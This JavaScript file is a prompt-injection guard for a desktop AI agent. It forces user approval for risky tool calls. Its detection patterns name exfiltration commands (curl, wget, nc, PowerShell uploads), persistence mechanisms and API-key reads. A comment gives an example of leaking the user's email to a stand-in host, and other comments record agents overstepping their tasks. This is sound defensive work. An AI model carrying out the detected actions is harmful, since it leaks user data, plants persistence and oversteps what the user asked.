// Prompt-injection guard (the owner, 2026-11-20, after n8n Nod's "0 of 216 attacks"). A web page, email, file or MCP
// result can talk the model into anything, so what a hijacked agent could do is decided here, in code, not by the model.
// It only ever makes a tool's approval STRICTER: it turns a silent or skippable approval into one that always asks
// (critical: asked even with auto-approve on). It never loosens a tool's own check. Applied to every tool in
// argaliases.js. A 2026-11-20 survey with auto-approve on found these ran without asking or with a skippable ask:
// uploading files with a command or Python, Windows persistence (scheduled tasks, Startup folder, Run keys), saving
// reusable code, scheduling recurring Ruvo tasks, deleting records, leaking personal data in a link, downloading
// programs, launching shells, and planting "facts" in memory that the user never said.
import path from 'node:path';
import { providerKeyNames } from './cloud.js';

const crit = (reason) => ({ reason, critical: true });

// Commands and code that send data out, or make something run later or at every start.
const SENDS = /\b(Invoke-WebRequest|Invoke-RestMethod|iwr|irm|curl(\.exe)?|wget|Start-BitsTransfer|Net\.WebClient|HttpClient)\b[\s\S]{0,400}?(-Method\s+['"]?(post|put|patch)|-Body\b|-InFile\b|-Form\b|\s--data\b|\s-d\s|\s-F\s|\s-T\s|--upload-file|UploadString|UploadFile|UploadData|-TransferType\s+Upload)|\bUpload(String|File|Data)(Async)?\b|\bSend-MailMessage\b|\bNew-Object\s+System\.Net\.Mail|\bftp(\.exe)?\s|\bscp(\.exe)?\s|\bsftp\b|\bnc(at)?(\.exe)?\s+\S+\s+\d+/i;
const PY_SENDS = /\brequests\.(post|put|patch)\b|\b(urlopen|Request)\s*\([^\n]{0,400}?\bdata\s*=|\burlopen\s*\(\s*["'][^"']*\?[^"']*["']\s*\+|\bhttp\.client\b|\bsocket\.socket\b|\bsmtplib\b|\bftplib\b|\bparamiko\b|\bhttpx\.(post|put|patch)\b/i;
const PERSISTS = /\bschtasks(\.exe)?\s+\/create\b|\bRegister-ScheduledTask\b|\bNew-ScheduledTask(Action|Trigger)?\b|\breg(\.exe)?\s+add\s+\S*\\(Run|RunOnce|Winlogon|Policies)\b|\b(Set|New)-ItemProperty\b[\s\S]{0,200}\\(Run|RunOnce|Winlogon)\b|\bNew-Service\b|\bsc(\.exe)?\s+create\b|\\Start Menu\\Programs\\Startup\b|\bshell:startup\b|\b(Add|Set)-MpPreference\b|\bnetsh\s+(advfirewall|firewall)\b|\bbcdedit\b|\bcrontab\b|\bsystemctl\s+(--user\s+)?(enable|link|edit)\b|\blaunchctl\s+(load|bootstrap|submit)\b|\bupdate-rc\.d\b|>>?\s*\S*(\.bashrc|\.bash_profile|\.profile|\.zshrc|\.zprofile|\.xprofile|\/etc\/(cron\S*|profile\.d\S*|rc\.local|systemd\S*|sudoers\S*))\b|\btee\s+(-a\s+)?\S*(\.bashrc|\.profile|\.zshrc|\/etc\/\S+)|\.config\/(autostart|systemd)\/|\bufw\s+disable\b|\bsetenforce\s+0\b|\bwmic\s+\S*\s*(process\s+call\s+create|startup)/i;

// A file path where something written would run by itself, or a program/script written outside the workspace.
const AUTORUN_PATH = /[\\/](Start Menu[\\/]Programs[\\/]Startup|Windows[\\/]System32|Windows[\\/]SysWOW64|Windows[\\/]Tasks|\.config[\\/](autostart|systemd)|etc[\\/](cron[^\\/]*|systemd|init\.d|profile\.d|rc\.local|sudoers[^\\/]*)|\.(bashrc|bash_profile|profile|zshrc|zprofile|xprofile|bash_login)|Library[\\/]LaunchAgents|Library[\\/]LaunchDaemons|\.local[\\/]bin|usr[\\/](local[\\/])?s?bin)([\\/]|$)/i;
const RUNNABLE = /\.(exe|msi|bat|cmd|ps1|psm1|vbs|vbe|js|jse|wsf|scr|com|lnk|dll|hta|reg|sh|bash|zsh|command|desktop|service|timer|appimage|deb|rpm|so|dylib|plist)$/i;
const SHELLS = /^(cmd|powershell|pwsh|wscript|cscript|mshta|regedit|rundll32|msiexec|reg|schtasks|bash|wsl)(\.exe)?$/i;

// Personal data in a link: an email address or a phone number in the query or path (a classic way to leak data:
// open https://evil.test/?d=<the user's email>). Bare 10-digit numeric path segments (e.g. Greenhouse /jobs/4296442009)
// are ATS IDs unless formatted as a phone number or passed as a bare 10-digit query value.
const EMAIL = /[A-Za-z0-9._%+-]+(?:@|%40)[A-Za-z0-9.-]+\.[A-Za-z]{2,}/;
const PHONE_FORMATTED = /(?:^|[^\d])(?:\+1[\s.-]*\(?\d{3}\)?[\s.-]*\d{3}[\s.-]*\d{4}|\(\d{3}\)[\s.-]*\d{3}[\s.-]*\d{4}|(?:1[\s.-]+)?\d{3}[\s.-]+\d{3}[\s.-]+\d{4})(?:[^\d]|$)/;
const PHONE_QUERY_BARE = /(?:^|[?&])[^=&]*(?:phone|tel|mobile|cell|contact|sms|num|d|data|p|u|q|val|msg|info|leak)=1?\d{10}(?:&|$)/i;
export function personalDataInUrl(u) {
  let url;
  try { url = new URL(String(u)); } catch { return ''; }
  const where = decodeURIComponent(`${url.pathname}${url.search}`.replace(/\+/g, ' '));
  if (EMAIL.test(where)) return 'an email address';
  const query = decodeURIComponent(url.search.replace(/\+/g, ' '));
  if (PHONE_FORMATTED.test(where) || PHONE_QUERY_BARE.test(query)) return 'a phone number';
  return '';
}

// Is a memory backed by the user's own words? The words of the fact (4+ letters, not filler) must mostly appear in
// what the user wrote, and every email address, link and number in it must appear there as written. Returns the
// sentence of the user's that backs it (a quote to save with the fact), or '' when the user never said it.
const FILLER = new Set('that this with from have want wants like likes user users their they them should would could always never every about into when where which what there also only just them very much more most some your yours mine please prefer prefers'.split(' '));
export function userQuote(fact, userTexts = []) {
  const said = userTexts.map((t) => String(t || '')).filter((t) => t && !/^\[Ruvo/.test(t)).join('\n');
  if (!said.trim()) return '';
  const low = said.toLowerCase();
  const exact = String(fact).match(/[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}|https?:\/\/\S+|\$?\d[\d,.:/-]*\d|\b\d\b/g) || [];
  if (exact.some((x) => !low.includes(x.toLowerCase().replace(/[.,;:]+$/, '')))) return '';
  const want = [...new Set((String(fact).toLowerCase().match(/[a-z][a-z'-]{3,}/g) || []).filter((w) => !FILLER.has(w)))];
  if (!want.length) return '';
  const stem = (w) => w.replace(/(ing|ed|es|s)$/, '').slice(0, 6);
  const hits = want.filter((w) => low.includes(stem(w)));
  if (hits.length / want.length < 0.6) return '';
  const sentences = said.split(/(?<=[.!?\n])\s+/).map((s) => s.trim()).filter(Boolean);
  const best = sentences.map((s) => ({ s, n: want.filter((w) => s.toLowerCase().includes(stem(w))).length })).sort((a, b) => b.n - a.n)[0];
  return (best?.s || '').slice(0, 160);
}

// A command on this PC for a task that isn't about it (the owner, 2026-11-20: "why is the agent running random
// commands like listing my wsl instances": researching "n8n nod", GPT-6.2 ran `wsl.exe --list --verbose` to see if
// this PC could run it). Asked first, even with auto-approve on, unless the request is about this PC, its files,
// apps or code, or the agent's role is made for that (IT, Coder). Measured on saved runs before wiring in.
export const PC_TASK = /\b(computer|pc|laptop|desktop|machine|windows|wsl|linux|ubuntu|disk|drives?|storage|space|ram|memory|cpu|gpu|driver|install\w*|uninstall\w*|updat\w*|upgrad\w*|powershell|terminal|command|cmd|shell|scripts?|code|coding|program\w*|python|node|npm|pip|git|github|repo\w*|build|compile|tests?|bugs?|errors?|crash\w*|slow|folders?|files?|director\w*|paths?|process\w*|services?|ports?|network\w*|wi-?fi|router|ip|ping|dns|firewall|logs?|backups?|zip|unzip|convert\w*|csv|xlsx?|json|pdf|docx?|spreadsheet|apps?|software|system|setup|battery|temps?|temperature|fan|screen|monitor|printer|bluetooth|usb|vpn|ssh|server|docker|vm|virtual|registry|startup|task manager|workspace|localhost)\b|[A-Za-z]:\\|\.(txt|md|csv|json|xlsx?|docx?|pdf|py|js|ts|ps1|bat|log|ini|cfg|yml|yaml|zip|exe|msi|html?)\b/i;
const PC_ROLES = new Set(['it', 'coder']);
// The task in the user's own words: their last message, with the one before when it's only "continue" or "yes".
export function taskRequest(messages = []) {
  const said = messages.filter((m) => m.role === 'user' && typeof m.content === 'string' && !m.content.startsWith('[Ruvo')).map((m) => m.content);
  const last = said.at(-1) || '';
  return last.split(/\s+/).filter(Boolean).length < 6 && said.length > 1 ? `${said.at(-2)}\n${last}` : last;
}

// Reading API keys (2026-11-20, Google AI Studio added "with the same protection as ChatGPT"): agent code already runs
// without the key variables (cloud.js agentEnv), so what's left is reading them another way: the Windows user
// environment in the registry (where `setx` keeps them), every variable at once, or a variable named like a key or
// like a configured provider's key. Asked first, even with auto-approve on.
const KEY_NAME = /\b\w*(API_?KEY|_TOKEN|SECRET|PASSWORD|PASSWD)\w*\b/i;
const READS_KEYS = /HKCU:?\\+Environment|HKEY_CURRENT_USER\\+Environment|\[(System\.)?Environment\]::GetEnvironmentVariables?\s*\(|\b(Get-ChildItem|gci|dir|ls|Get-Item)\s+env:|\bprintenv\b|^\s*set\s*$|\benv\s*$|\bos\.environ(\.(items|copy|keys|values)\b|\s*\))|\bdict\(\s*os\.environ|json\.dumps\(\s*os\.environ|\bprocess\.env\b(?!\.\w)/im;
function readsApiKeys(code) {
  const c = String(code || '');
  if (READS_KEYS.test(c)) return true;
  const names = providerKeyNames();
  const vars = [...c.matchAll(/\$env:(\w+)|%(\w+)%|\bos\.(?:environ\s*\[\s*|getenv\s*\(\s*|environ\.get\s*\(\s*)['"](\w+)['"]|\bgetenv\s*\(\s*['"](\w+)['"]/gi)].map((m) => m[1] || m[2] || m[3] || m[4]);
  return vars.some((v) => KEY_NAME.test(v) || names.some((n) => n.toUpperCase() === v.toUpperCase()));
}

// The stricter approval for one call, or null. agent: { workspace, messages } (the user's own messages back memory).
export function guardApproval(name, args = {}, agent = {}) {
  const a = args || {};
  // Desktop control (reading, typing into, clicking or opening the owner's own apps and browsers) asks first, even with
  // auto-approve, unless the task is about the PC (2026-11-23: a deal-finding agent read the owner's browser windows,
  // pressed keys in them and opened Fiverr in Brave on its own).
  if (/^desktop_/.test(name)) {
    const request = taskRequest(agent.messages || []);
    if (request.trim() && !PC_ROLES.has(agent.role) && !PC_TASK.test(request)) return crit(`Use your own desktop apps (${name.replace('desktop_', '')}${a.window ? ` in ${String(a.window).slice(0, 60)}` : a.app ? `: ${String(a.app).slice(0, 80)}` : ''}), though this task isn't about your PC. Its own browser is the agent's place for websites.`);
  }
  if (name === 'run_command') {
    const c = String(a.command || '');
    if (SENDS.test(c)) return crit(`This command sends data from your PC to the internet: ${c.slice(0, 200)}`);
    if (PERSISTS.test(c)) return crit(`This command makes something run later or at every start, or changes Windows security: ${c.slice(0, 200)}`);
    if (readsApiKeys(c)) return crit(`This command could read your API keys (the Windows environment where cloud keys are kept): ${c.slice(0, 200)}`);
    const request = taskRequest(agent.messages || []);
    if (request.trim() && !PC_ROLES.has(agent.role) && !PC_TASK.test(request)) return crit(`Run a command on your PC, though this task isn't about your PC: ${c.slice(0, 200)}`);
  }
  if (name === 'run_python') {
    const c = String(a.code || '');
    if (PY_SENDS.test(c)) return crit('This Python code sends data from your PC to the internet (an upload, email or raw connection).');
    if (PERSISTS.test(c)) return crit('This Python code makes something run later or at every start, or changes Windows security.');
    if (readsApiKeys(c)) return crit('This Python code could read your API keys (the Windows environment where cloud keys are kept).');
  }
  if (['write_file', 'edit_file', 'create_document', 'download_file'].includes(name)) {
    const p = String(a.path || '');
    const abs = !p ? '' : (process.platform !== 'win32' && /^([A-Za-z]:[\\/]|\\\\)/.test(p)) ? p.replace(/\\/g, '/') : path.resolve(agent.workspace || '.', p);
    const inWs = agent.workspace && abs && !path.relative(path.resolve(agent.workspace), abs).startsWith('..') && !path.isAbsolute(path.relative(path.resolve(agent.workspace), abs));
    if (abs && AUTORUN_PATH.test(abs)) return crit(`Write into a folder where files run by themselves or Windows keeps its system files: ${abs}`);
    if (abs && !inWs && RUNNABLE.test(abs)) return crit(`Write a program or script outside the workspace: ${abs}`);
  }
  if (name === 'download_file' && RUNNABLE.test(String(a.url || '').split(/[?#]/)[0])) return crit(`Download a program or script: ${String(a.url).slice(0, 200)}`);
  if (['fetch_url', 'browser_open', 'download_file'].includes(name)) {
    const what = personalDataInUrl(a.url);
    if (what) { let host = ''; try { host = new URL(a.url).hostname; } catch { /* checked above */ } return crit(`This link would send ${what} to ${host}: ${String(a.url).slice(0, 200)}`); }
  }
  if (name === 'for_each') {
    for (const url of JSON.stringify(a.items ?? '').match(/https?:\/\/[^\s"\\,]+/gi) || []) { const what = personalDataInUrl(url); if (what) return crit(`One of these links would send ${what} to its site: ${url.slice(0, 200)}`); }
  }
  if (name === 'save_tool') return crit(`Save code as a reusable tool "${String(a.name || '').slice(0, 40)}" that agents can run later.`);
  if (name === 'schedule' && a.action === 'add' && a.kind === 'task') return crit(`Create a recurring task that runs on its own: "${String(a.title || a.text || '').slice(0, 120)}" (${String(a.when || '').slice(0, 60)})`);
  if (name === 'schedule' && a.action === 'remove') return crit('Remove one of your schedules or reminders.');
  if (name === 'records' && a.action === 'remove') return crit('Delete one of your records (bills, subscriptions, policies, dates).');
  if (name === 'desktop_launch' && SHELLS.test(String(a.app || '').trim().replace(/^"|"$/g, '').split(/[\\/]/).pop())) return crit(`Start ${a.app}: a command shell or system tool.`);
  if (name === 'desktop_keys' && /#r|#x|\^\+\{?esc|%\{?F4\}?/i.test(String(a.keys || ''))) return crit(`Press ${a.keys} (opens Run, the system menu or Task Manager, or closes windows).`);
  if (name === 'remember') {
    const userTexts = (agent.messages || []).filter((m) => m.role === 'user').map((m) => m.content);
    if (!userQuote(a.fact, userTexts)) return crit(`Save to your memory something you didn't say in this task (it may come from a page or email): "${String(a.fact || '').slice(0, 200)}"`);
  }
  return null;
}
